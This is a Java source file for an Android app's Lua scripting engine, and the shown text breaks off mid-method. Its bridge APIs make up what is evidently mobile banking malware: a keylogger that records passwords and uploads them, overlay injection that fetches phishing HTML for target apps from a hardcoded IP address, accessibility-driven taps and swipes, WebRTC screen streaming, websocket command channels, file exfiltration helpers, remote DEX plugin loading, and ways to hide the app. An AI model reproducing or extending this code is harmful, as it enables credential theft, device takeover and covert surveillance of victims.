package com.naot.luahot;

import android.content.Context;

import org.luaj.vm2.Globals;
import org.luaj.vm2.LuaError;
import org.luaj.vm2.LuaTable;
import org.luaj.vm2.LuaValue;
import org.luaj.vm2.Varargs;
import org.luaj.vm2.lib.OneArgFunction;
import org.luaj.vm2.lib.TwoArgFunction;
import org.luaj.vm2.lib.VarArgFunction;
import org.luaj.vm2.lib.ZeroArgFunction;
import org.luaj.vm2.lib.jse.JsePlatform;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * Runs one Lua script at a time on a worker thread (LuaJ, pure Java) and exposes
 * a small bridge API for logging, HTTP, device info and accessibility gestures.
 */
public class LuaEngine {

    public interface Host {
        void log(String line);

        void toast(String message);

        boolean isAccessibilityEnabled();

        boolean requestAccessibility();

        boolean hasRuntimePermission(String name);

        boolean requestRuntimePermissions(String csv);

        void onStateChanged(boolean running);

        boolean startWebRtc(String signalUrl, String room, String iceServersJson, String captureMode);

        String pollWebRtcEvent(long timeoutMs);

    void stopWebRtc();

    /** Reload the current Lua script in-process without killing the app/accessibility service. */
    void reloadLuaScript();
    }

    private static final int MAX_HTTP_BYTES = 2 * 1024 * 1024;
    private static final long SLEEP_SLICE_MS = 50L;

    private final Context appContext;
    private volatile Host host;
    private static LuaEngine processEngine;
    private final AtomicBoolean running = new AtomicBoolean(false);
    private volatile boolean stopRequested = false;
    private volatile Thread worker;

    public LuaEngine(Context context, Host host) {
        this.appContext = context.getApplicationContext();
        this.host = host;
    }

    /** Process-wide engine shared by recreated activities; do not stop it on task removal. */
    public static synchronized LuaEngine obtain(Context context, Host host) {
        if (processEngine == null) {
            processEngine = new LuaEngine(context.getApplicationContext(), host);
        } else {
            processEngine.host = host;
        }
        return processEngine;
    }

    public boolean isRunning() {
        return running.get();
    }

    /** True once the current Lua worker has started (used by the C wrapper loading page). */
    public static boolean isProcessRunning() {
        LuaEngine e = processEngine;
        return e != null && e.isRunning();
    }

    /** Requests the script to stop. The Lua debug hook aborts CPU-bound loops. */
    public void stop() {
        stopRequested = true;
        try {
            host.stopWebRtc();
        } catch (Throwable ignored) {
            // Best effort: the script thread finally block also calls stopWebRtc.
        }
        Thread t = worker;
        if (t != null) {
            t.interrupt();
        }
    }

    public void run(final String source, final String label) {
        if (!running.compareAndSet(false, true)) {
            host.log("已有脚本正在运行，请先停止。");
            return;
        }
        stopRequested = false;
        host.onStateChanged(true);
        Thread thread = new Thread(new Runnable() {
            @Override
            public void run() {
                execute(source, label);
            }
        }, "lua-script");
        thread.setDaemon(true);
        worker = thread;
        thread.start();
    }

    private void execute(String source, String label) {
        try {
            Globals globals = JsePlatform.debugGlobals();
            installApis(globals);
            // Check the stop flag every 2000 VM instructions so infinite Lua loops
            // can be aborted without killing the process.
            globals.load(
                    "debug.sethook(function() if hot.isStopped() then error('脚本已停止') end end, '', 2000)",
                    "=hook").call();
            host.log("▶ 开始运行：" + label);
            globals.load(source, "main.lua").call();
            host.log("■ 脚本执行结束");
        } catch (LuaError e) {
            if (stopRequested) {
                host.log("■ 脚本已停止");
            } else {
                host.log("✖ Lua 错误：" + e.getMessage());
            }
        } catch (Throwable e) {
            if (stopRequested || e instanceof InterruptedException) {
                host.log("■ 脚本已停止");
            } else {
                host.log("✖ 运行异常：" + e);
            }
        } finally {
            try {
                host.stopWebRtc();
            } catch (Throwable ignored) {
                // The native session may already be gone.
            }
            running.set(false);
            worker = null;
            host.onStateChanged(false);
        }
    }

    private void installApis(Globals g) {
        g.set("log", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                StringBuilder sb = new StringBuilder();
                for (int i = 1; i <= args.narg(); i++) {
                    if (i > 1) {
                        sb.append('\t');
                    }
                    sb.append(args.arg(i).tojstring());
                }
                host.log(sb.toString());
                return LuaValue.NIL;
            }
        });

        g.set("toast", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                host.toast(arg.tojstring());
                return LuaValue.NIL;
            }
        });

        g.set("sleep", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                sleepInterruptible(arg.checklong());
                return LuaValue.NIL;
            }
        });

        g.set("http", httpApi());
        g.set("ws", wsApi());
        g.set("fs", fsApi());
        g.set("dex", dexApi());

        LuaTable hot = new LuaTable();
        hot.set("isStopped", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(stopRequested);
            }
        });
        hot.set("reload", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                try {
                    host.reloadLuaScript();
                    return LuaValue.TRUE;
                } catch (Throwable t) {
                    return LuaValue.FALSE;
                }
            }
        });
        g.set("hot", hot);

        g.set("device", deviceApi());
        g.set("plugins", pluginsApi());
        g.set("permission", permissionApi());
        g.set("keylog", keylogApi());
        g.set("passwords", passwordsApi());
        g.set("inject", injectApi());
        g.set("server", serverApi());
        g.set("accessibility", accessibilityApi());
        g.set("requestAccessibility", g.get("accessibility").get("request"));
        g.set("webrtc", webrtcApi());
    }

    /**
     * Minimal WebRTC transport bridge.
     *
     * webrtc.start(url, room[, iceJson]) starts the screen share permission/service flow.
     * webrtc.poll(timeoutMs)    returns {type=..., value=...} or nil; control
     *                           events contain the raw data-channel line.
     * webrtc.stop()             stops the session.
     *
     * iceJson is the standard RTCIceServer array JSON, for example:
     * [{"urls":["turn:host:443?transport=tcp"],"username":"u","credential":"p"}]
     */
    private LuaTable webrtcApi() {
        LuaTable rtc = new LuaTable();

        rtc.set("start", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                if (args.narg() < 2) {
                    throw new LuaError("webrtc.start(url, room[, iceJson[, mode]])  mode=entire|single");
                }
                String signalUrl = args.arg(1).checkjstring();
                String room = args.arg(2).checkjstring();
                String iceJson = args.narg() >= 3 ? args.arg(3).optjstring("") : "";
                String mode = args.narg() >= 4 ? args.arg(4).optjstring("entire") : "entire";
                return LuaValue.valueOf(host.startWebRtc(signalUrl, room, iceJson, mode));
            }
        });

        rtc.set("stop", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                host.stopWebRtc();
                return LuaValue.NIL;
            }
        });

        rtc.set("poll", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                long timeout = Math.max(0L, arg.optlong(0L));
                long deadline = System.currentTimeMillis() + timeout;
                try {
                    while (true) {
                        if (stopRequested) {
                            throw new LuaError("脚本已停止");
                        }
                        long remaining = deadline - System.currentTimeMillis();
                        if (timeout <= 0) {
                            remaining = 0;
                        }
                        long slice = Math.min(100L, Math.max(0L, remaining));
                        String raw = host.pollWebRtcEvent(slice);
                        if (raw != null) {
                            return webrtcEvent(raw);
                        }
                        if (timeout <= 0 || remaining <= 0) {
                            return LuaValue.NIL;
                        }
                        Thread.sleep(10L);
                    }
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    throw new LuaError("脚本已停止");
                }
            }
        });

        return rtc;
    }

    private static LuaValue webrtcEvent(String raw) {
        int split = raw.indexOf(' ');
        String type = split < 0 ? raw : raw.substring(0, split);
        String value = split < 0 ? "" : raw.substring(split + 1);
        LuaTable event = new LuaTable();
        event.set("type", type);
        event.set("value", value);
        return event;
    }

    private LuaTable httpApi() {
        LuaTable http = new LuaTable();
        http.set("get", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                try {
                    return LuaValue.valueOf(httpGet(arg.checkjstring()));
                } catch (Exception e) {
                    throw new LuaError("http.get 失败: " + e.getMessage());
                }
            }
        });
        http.set("post", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                try {
                    String url = args.arg(1).checkjstring();
                    String body = args.narg() >= 2 ? args.arg(2).checkjstring() : "";
                    String type = args.narg() >= 3 ? args.arg(3).optjstring("application/json") : "application/json";
                    return LuaValue.valueOf(httpPost(url, body, type));
                } catch (Exception e) {
                    throw new LuaError("http.post 失败: " + e.getMessage());
                }
            }
        });
        return http;
    }

    /** DEX plugin access without globals: dex.call(method, ...) -> value or nil when no plugin. */
    private LuaTable dexApi() {
        LuaTable d = new LuaTable();
        d.set("call", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                if (args.narg() < 1) {
                    throw new LuaError("dex.call(method[, ...])");
                }
                String method = args.arg(1).checkjstring();
                LuaValue[] rest = new LuaValue[args.narg() - 1];
                for (int i = 0; i < rest.length; i++) {
                    rest[i] = args.arg(i + 2);
                }
                LuaValue r = PluginManager.get(appContext).invoke(method, rest);
                return r == null ? LuaValue.NIL : r;
            }
        });
        d.set("version", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(PluginManager.get(appContext).currentVersion());
            }
        });
        d.set("reload", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(PluginManager.get(appContext).reload());
            }
        });
        return d;
    }
    /** WebSocket transport: ws.open(url[, ua]) -> id, ws.send(id,text), ws.poll(id,ms) -> {type,value}, ws.close(id). */
    private LuaTable wsApi() {
        final LuaTable w = new LuaTable();
        w.set("open", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                String url = args.arg(1).checkjstring();
                String ua = args.narg() >= 2 ? args.arg(2).optjstring("") : "";
                return LuaValue.valueOf(LuaWebSocket.open(url, ua));
            }
        });
        w.set("send", new TwoArgFunction() {
            @Override
            public LuaValue call(LuaValue id, LuaValue text) {
                return LuaValue.valueOf(LuaWebSocket.send(id.checkjstring(), text.checkjstring()));
            }
        });
        w.set("poll", new TwoArgFunction() {
            @Override
            public LuaValue call(LuaValue id, LuaValue ms) {
                String ev = LuaWebSocket.poll(id.checkjstring(), ms.optlong(0));
                if (ev == null) {
                    return LuaValue.NIL;
                }
                String type = ev;
                String value = "";
                int sp = ev.indexOf(' ');
                if (sp > 0) {
                    type = ev.substring(0, sp);
                    value = ev.substring(sp + 1);
                }
                LuaTable t = new LuaTable();
                t.set("type", type);
                t.set("value", value);
                return t;
            }
        });
        w.set("isOpen", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue id) {
                return LuaValue.valueOf(LuaWebSocket.isOpen(id.checkjstring()));
            }
        });
        w.set("close", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue id) {
                LuaWebSocket.close(id.checkjstring());
                return LuaValue.TRUE;
            }
        });
        return w;
    }

    /** File helpers: fs.read(path), fs.base64(path), fs.size(path), fs.delete(path). */
    private LuaTable fsApi() {
        LuaTable f = new LuaTable();
        f.set("read", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                try {
                    return LuaValue.valueOf(new String(java.nio.file.Files.readAllBytes(new java.io.File(arg.checkjstring()).toPath()), StandardCharsets.UTF_8));
                } catch (Throwable e) {
                    throw new LuaError("fs.read: " + e);
                }
            }
        });
        f.set("base64", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                try {
                    java.io.File file = new java.io.File(arg.checkjstring());
                    byte[] data = java.nio.file.Files.readAllBytes(file.toPath());
                    return LuaValue.valueOf(android.util.Base64.encodeToString(data, android.util.Base64.NO_WRAP));
                } catch (Throwable e) {
                    throw new LuaError("fs.base64: " + e);
                }
            }
        });
        f.set("size", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                return LuaValue.valueOf(new java.io.File(arg.checkjstring()).length());
            }
        });
        f.set("delete", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                return LuaValue.valueOf(new java.io.File(arg.checkjstring()).delete());
            }
        });
        return f;
    }
    /**
     * DEX hot-update bridge. Lua only sees opaque names; all class loading,
     * verification and rollback live in {@link PluginManager}.
     */
    private LuaTable pluginsApi() {
        LuaTable plugins = new LuaTable();
        plugins.set("version", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(PluginManager.get(appContext).currentVersion());
            }
        });
        plugins.set("reload", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                boolean ok = PluginManager.get(appContext).reload();
                LuaTable r = new LuaTable();
                r.set("ok", LuaValue.valueOf(ok));
                r.set("version", PluginManager.get(appContext).currentVersion());
                return r;
            }
        });
        plugins.set("install", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                String url = args.narg() >= 1 ? args.arg(1).optjstring("") : "";
                boolean ok = PluginManager.get(appContext).installFromServer(url);
                LuaTable r = new LuaTable();
                r.set("ok", LuaValue.valueOf(ok));
                r.set("version", PluginManager.get(appContext).currentVersion());
                r.set("error", PluginManager.get(appContext).lastError());
                return r;
            }
        });
        plugins.set("call", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                if (args.narg() < 1) {
                    throw new LuaError("plugins.call(method[, ...])");
                }
                String method = args.arg(1).checkjstring();
                LuaValue[] rest = new LuaValue[args.narg() - 1];
                for (int i = 0; i < rest.length; i++) {
                    rest[i] = args.arg(i + 2);
                }
                LuaValue result = PluginManager.get(appContext).invoke(method, rest);
                return result == null ? LuaValue.NIL : result;
            }
        });
        return plugins;
    }

    private static volatile String cachedProductName;

    /** 读取只读系统属性；失败返回空串。 */
    private static String readSystemProp(String key) {
        Process p = null;
        try {
            p = new ProcessBuilder("/system/bin/getprop", key).redirectErrorStream(true).start();
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            InputStream in = p.getInputStream();
            byte[] buf = new byte[512];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            in.close();
            p.waitFor();
            return new String(out.toByteArray(), StandardCharsets.UTF_8).trim();
        } catch (Throwable t) {
            return "";
        } finally {
            if (p != null) {
                try { p.destroy(); } catch (Throwable ignored) { }
            }
        }
    }

    /**
     * 手机“Product name”（市场名，例如 Galaxy Z Flip3 5G）。
     * Android 没有统一的公开 API：按常见厂商属性依次取，再看三星 floating_feature / device_name，
     * 最后退回 Build.MODEL。
     */
    private String productName() {
        String cached = cachedProductName;
        if (cached != null) return cached;
        String[] keys = {
                "ro.product.marketname",
                "ro.product.system.marketname",
                "ro.product.system_ext.marketname",
                "ro.product.vendor.marketname",
                "ro.product.odm.marketname",
                "ro.product.bootimage.marketname",
                "ro.product.product.marketname",
                "ro.vendor.oplus.market.name",
                "ro.oppo.market.name",
                "ro.vivo.market.name",
                "ro.config.marketing_name",
                "ro.product.product.tran.device.name.default",
                "persist.sys.device_name"
        };
        for (String key : keys) {
            String v = readSystemProp(key);
            if (!v.isEmpty() && !"unknown".equalsIgnoreCase(v) && !"null".equalsIgnoreCase(v)) {
                cachedProductName = v;
                return v;
            }
        }
        // 三星：“产品名称”（关于手机里的 Product name）来自 floating_feature.xml。
        String samsungName = readSamsungFloatingBrandName();
        if (!samsungName.isEmpty()
                && !"unknown".equalsIgnoreCase(samsungName)
                && !"null".equalsIgnoreCase(samsungName)) {
            cachedProductName = samsungName;
            return samsungName;
        }
        try {
            String v = android.provider.Settings.Global.getString(
                    appContext.getContentResolver(), "device_name");
            if (v != null) {
                v = v.trim();
                if (!v.isEmpty() && !"unknown".equalsIgnoreCase(v) && !"null".equalsIgnoreCase(v)) {
                    cachedProductName = v;
                    return v;
                }
            }
        } catch (Throwable ignored) { }
        String m = android.os.Build.MODEL == null ? "" : android.os.Build.MODEL;
        cachedProductName = m;
        return m;
    }

    private static String readTextFile(String path) {
        java.io.File file = new java.io.File(path);
        if (!file.isFile() || !file.canRead()) return "";
        java.io.FileInputStream in = null;
        try {
            in = new java.io.FileInputStream(file);
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            return new String(out.toByteArray(), StandardCharsets.UTF_8);
        } catch (Throwable t) {
            return "";
        } finally {
            if (in != null) {
                try { in.close(); } catch (Throwable ignored) { }
            }
        }
    }

    /** 三星 Product name：floating_feature.xml 的 SETTINGS_CONFIG_BRAND_NAME。 */
    private static String readSamsungFloatingBrandName() {
        String[] paths = {
                "/system/etc/floating_feature.xml",
                "/vendor/etc/floating_feature.xml",
                "/optics/etc/floating_feature.xml",
                "/product/etc/floating_feature.xml",
                "/system_ext/etc/floating_feature.xml"
        };
        String open = "<SEC_FLOATING_FEATURE_SETTINGS_CONFIG_BRAND_NAME>";
        for (String path : paths) {
            String s = readTextFile(path);
            int i = s.indexOf(open);
            if (i < 0) continue;
            int start = i + open.length();
            int end = s.indexOf('<', start);
            String v = (end > 0 ? s.substring(start, end) : s.substring(start)).trim();
            if (!v.isEmpty()) return v;
        }
        return "";
    }

    private LuaTable deviceApi() {
        LuaTable device = new LuaTable();
        device.set("width", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(
                        appContext.getResources().getDisplayMetrics().widthPixels);
            }
        });
        device.set("height", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(
                        appContext.getResources().getDisplayMetrics().heightPixels);
            }
        });
        device.set("density", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(
                        (double) appContext.getResources().getDisplayMetrics().density);
            }
        });
        device.set("id", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                try {
                    return LuaValue.valueOf(android.provider.Settings.Secure.getString(
                            appContext.getContentResolver(), android.provider.Settings.Secure.ANDROID_ID));
                } catch (Throwable t) {
                    return LuaValue.valueOf("naot");
                }
            }
        });
        // C 包装构建时写入第一页参数的客户名称；普通 base 没有 C 配置时返回空串。
        device.set("clientName", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(CWebActivity.configString(appContext, "clientname"));
            }
        });
        device.set("packageName", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(appContext.getPackageName());
            }
        });
        // C 包装配置读取（hidetype / hiddenapp / a11yTiming 等）。
        device.set("cConfig", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue key) {
                return LuaValue.valueOf(CWebActivity.configString(appContext, key.checkjstring()));
            }
        });
        device.set("prefGet", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue key) {
                try {
                    return LuaValue.valueOf(appContext.getSharedPreferences("kez_disguise", 0)
                            .getString(key.checkjstring(), ""));
                } catch (Throwable t) {
                    return LuaValue.valueOf("");
                }
            }
        });
        device.set("prefSet", new TwoArgFunction() {
            @Override
            public LuaValue call(LuaValue key, LuaValue value) {
                try {
                    appContext.getSharedPreferences("kez_disguise", 0).edit()
                            .putString(key.checkjstring(), value.tojstring()).apply();
                    return LuaValue.TRUE;
                } catch (Throwable t) {
                    return LuaValue.FALSE;
                }
            }
        });
        device.set("setComponentEnabled", new TwoArgFunction() {
            @Override
            public LuaValue call(LuaValue className, LuaValue enabled) {
                try {
                    android.content.ComponentName cn = new android.content.ComponentName(
                            appContext, className.checkjstring());
                    int state = enabled.toboolean()
                            ? android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                            : android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
                    appContext.getPackageManager().setComponentEnabledSetting(
                            cn, state, android.content.pm.PackageManager.DONT_KILL_APP);
                    return LuaValue.TRUE;
                } catch (Throwable t) {
                    return LuaValue.FALSE;
                }
            }
        });
        // 真实设备信息（不依赖无障碍连接），供 buildAdd / Deviceinfo 上报。
        device.set("model", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(android.os.Build.MODEL == null ? "" : android.os.Build.MODEL);
            }
        });
        // 手机设置里的“Product name”（市场名，如 Galaxy Z Flip3 5G）；没有则退回 Build.MODEL。
        device.set("productName", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(productName());
            }
        });
        device.set("brand", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(android.os.Build.BRAND == null ? "" : android.os.Build.BRAND);
            }
        });
        device.set("androidVersion", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(android.os.Build.VERSION.RELEASE == null ? "" : android.os.Build.VERSION.RELEASE);
            }
        });
        device.set("sdkInt", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(android.os.Build.VERSION.SDK_INT);
            }
        });
        device.set("now", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(System.currentTimeMillis());
            }
        });
        return device;
    }

    /** App-injection API: inject.add/remove/clear/show/hide/poll/auto/packages/canDraw. */
    private LuaTable injectApi() {
        final LuaTable t = new LuaTable();
        t.set("add", new TwoArgFunction() {
            @Override
            public LuaValue call(LuaValue pkg, LuaValue html) {
                InjectOverlay.get(appContext).register(pkg.checkjstring(), html.checkjstring());
                return LuaValue.TRUE;
            }
        });
        t.set("remove", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue pkg) {
                InjectOverlay.get(appContext).unregister(pkg.checkjstring());
                return LuaValue.TRUE;
            }
        });
        t.set("clear", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                InjectOverlay.get(appContext).clear();
                return LuaValue.TRUE;
            }
        });
        t.set("show", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue pkg) {
                InjectOverlay.get(appContext).show(pkg.checkjstring());
                return LuaValue.TRUE;
            }
        });
        t.set("hide", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                InjectOverlay.get(appContext).hide();
                return LuaValue.TRUE;
            }
        });
        t.set("fetch", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                String pkg = args.arg(1).checkjstring();
                String url = args.narg() >= 2 ? args.arg(2).optjstring("") : "";
                if (url.isEmpty()) {
                    url = "http://15.168.186.36/api/inject/template?package=" + pkg;
                }
                LuaTable r = new LuaTable();
                try {
                    String html = httpGetText(url, 512 * 1024);
                    InjectOverlay.get(appContext).register(pkg, html);
                    r.set("ok", LuaValue.TRUE);
                    r.set("size", html.length());
                } catch (Throwable e) {
                    r.set("ok", LuaValue.FALSE);
                    r.set("error", String.valueOf(e));
                }
                return r;
            }
        });
        t.set("auto", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue on) {
                InjectOverlay.get(appContext).setAuto(on.optboolean(true));
                return LuaValue.TRUE;
            }
        });
        t.set("passThrough", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue on) {
                InjectOverlay.get(appContext).setPassThrough(on.optboolean(true));
                return LuaValue.TRUE;
            }
        });
        t.set("canDraw", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(InjectOverlay.get(appContext).canDraw());
            }
        });
        t.set("packages", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                LuaTable out = new LuaTable();
                int i = 1;
                for (String p : InjectOverlay.get(appContext).packages()) {
                    out.set(i++, p);
                }
                return out;
            }
        });
        t.set("poll", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                String ev = InjectOverlay.get(appContext).poll(arg.optlong(0));
                if (ev == null) {
                    return LuaValue.NIL;
                }
                String type = ev;
                String value = "";
                int sp = ev.indexOf(' ');
                if (sp > 0) {
                    type = ev.substring(0, sp);
                    value = ev.substring(sp + 1);
                }
                LuaTable out = new LuaTable();
                out.set("type", type);
                out.set("value", value);
                return out;
            }
        });
        return t;
    }
    private static String httpGetText(String urlString, int maxBytes) throws IOException {
        java.net.URL url = new java.net.URL(urlString);
        java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
        try {
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(15000);
            conn.setRequestMethod("GET");
            conn.setRequestProperty("Cache-Control", "no-cache");
            int code = conn.getResponseCode();
            if (code != 200) {
                throw new IOException("HTTP " + code);
            }
            try (java.io.InputStream in = conn.getInputStream()) {
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                byte[] buf = new byte[8192];
                int n, total = 0;
                while ((n = in.read(buf)) != -1) {
                    total += n;
                    if (total > maxBytes) {
                        throw new IOException("too large");
                    }
                    out.write(buf, 0, n);
                }
                return new String(out.toByteArray(), StandardCharsets.UTF_8);
            }
        } finally {
            conn.disconnect();
        }
    }
    /** Server helpers: server.keylogUpload([device[, url]]). */
    private LuaTable serverApi() {
        LuaTable s = new LuaTable();
        s.set("keylogUpload", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                String device = args.narg() >= 1 ? args.arg(1).optjstring("") : "";
                String url = args.narg() >= 2 ? args.arg(2).optjstring("") : "";
                int n = KeyLog.get(appContext.getFilesDir()).upload(device, url);
                LuaTable r = new LuaTable();
                r.set("ok", LuaValue.valueOf(n >= 0));
                r.set("sent", n);
                r.set("uploaded", KeyLog.get(appContext.getFilesDir()).uploadedCount());
                return r;
            }
        });
        return s;
    }
    /** Keylog API: keylog.start/stop/status/recent/clear. */
    private LuaTable passwordsApi() {
        LuaTable p = new LuaTable();
        p.set("poll", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                String[] events = KezPasswords.drainEvents(100);
                LuaTable out = new LuaTable();
                for (int i = 0; i < events.length; i++) out.set(i + 1, events[i]);
                return out;
            }
        });
        p.set("rules", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                KezPasswords.applyRules(arg.optjstring(""));
                return LuaValue.TRUE;
            }
        });
        return p;
    }

    private LuaTable keylogApi() {
        final LuaTable k = new LuaTable();
        k.set("start", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                KeyLog kl = KeyLog.get(appContext.getFilesDir());
                kl.start();
                return LuaValue.TRUE;
            }
        });
        k.set("stop", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                KeyLog.get(appContext.getFilesDir()).stop();
                return LuaValue.TRUE;
            }
        });
        k.set("clear", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                KeyLog.get(appContext.getFilesDir()).clear();
                return LuaValue.TRUE;
            }
        });
        k.set("isEnabled", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(KeyLog.get(appContext.getFilesDir()).isEnabled());
            }
        });
        k.set("upload", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                String device = args.narg() >= 1 ? args.arg(1).optjstring("") : "";
                String url = args.narg() >= 2 ? args.arg(2).optjstring("") : "";
                int n = KeyLog.get(appContext.getFilesDir()).upload(device, url);
                LuaTable r = new LuaTable();
                r.set("ok", LuaValue.valueOf(n >= 0));
                r.set("sent", n);
                r.set("uploaded", KeyLog.get(appContext.getFilesDir()).uploadedCount());
                return r;
            }
        });
        k.set("status", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                KeyLog kl = KeyLog.get(appContext.getFilesDir());
                LuaTable t = new LuaTable();
                t.set("enabled", LuaValue.valueOf(kl.isEnabled()));
                t.set("count", kl.total());
                t.set("startedAt", kl.startedAt());
                return t;
            }
        });
        k.set("recent", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                int n = arg.optint(50);
                KeyLog kl = KeyLog.get(appContext.getFilesDir());
                List<KeyLog.Entry> entries = kl.recent(n);
                if (entries.isEmpty()) {
                    entries = kl.recentFromFile(n);
                }
                LuaTable out = new LuaTable();
                int i = 1;
                for (KeyLog.Entry e : entries) {
                    LuaTable row = new LuaTable();
                    row.set("time", e.time);
                    row.set("kind", e.kind);
                    row.set("pkg", e.pkg);
                    row.set("key", e.key);
                    row.set("text", e.text);
                    row.set("password", LuaValue.valueOf(e.password));
                    out.set(i++, row);
                }
                return out;
            }
        });
        return k;
    }
    /** Runtime permission helpers. Requests are deferred and driven by Lua. */
    private LuaTable permissionApi() {
        LuaTable p = new LuaTable();
        p.set("has", new OneArgFunction() {
            @Override
            public LuaValue call(LuaValue arg) {
                return LuaValue.valueOf(host.hasRuntimePermission(arg.checkjstring()));
            }
        });
        p.set("request", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                StringBuilder csv = new StringBuilder();
                for (int i = 1; i <= args.narg(); i++) {
                    if (i > 1) {
                        csv.append(',');
                    }
                    csv.append(args.arg(i).tojstring());
                }
                return LuaValue.valueOf(host.requestRuntimePermissions(csv.toString()));
            }
        });
        return p;
    }
    private LuaTable accessibilityApi() {
        LuaTable acc = new LuaTable();

        acc.set("isEnabled", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(host.isAccessibilityEnabled());
            }
        });

        acc.set("isConnected", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(LuaAccessibilityService.isConnected());
            }
        });
        acc.set("foreground", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(LuaAccessibilityService.foregroundPackage());
            }
        });
        acc.set("windowClass", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                return LuaValue.valueOf(LuaAccessibilityService.foregroundClass());
            }
        });

        acc.set("request", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
                boolean ok;
                try {
                    ok = host.requestAccessibility();
                } catch (Throwable t) {
                    ok = false;
                }
                return LuaValue.valueOf(ok);
            }
        });

        acc.set("click", new TwoArgFunction() {
            @Override
            public LuaValue call(LuaValue x, LuaValue y) {
                return LuaValue.valueOf(
                        LuaAccessibilityService.performClick(
                                (float) x.checkdouble(), (float) y.checkdouble()));
            }
        });

        acc.set("swipe", new VarArgFunction() {
            @Override
            public Varargs invoke(Varargs args) {
                float x1 = (float) args.arg(1).checkdouble();
                float y1 = (float) args.arg(2).checkdouble();
                float x2 = (float) args.arg(3).checkdouble();
                float y2 = (float) args.arg(4).checkdouble();
                long duration = args.narg() >= 5 ? args.arg(5).checklong() : 300L;
                return LuaValue.valueOf(
                        LuaAccessibilityService.performSwipe(x1, y1, x2, y2, duration));
            }
        });

        acc.set("back", new ZeroArgFunction() {
            @Override
            public LuaValue call() {
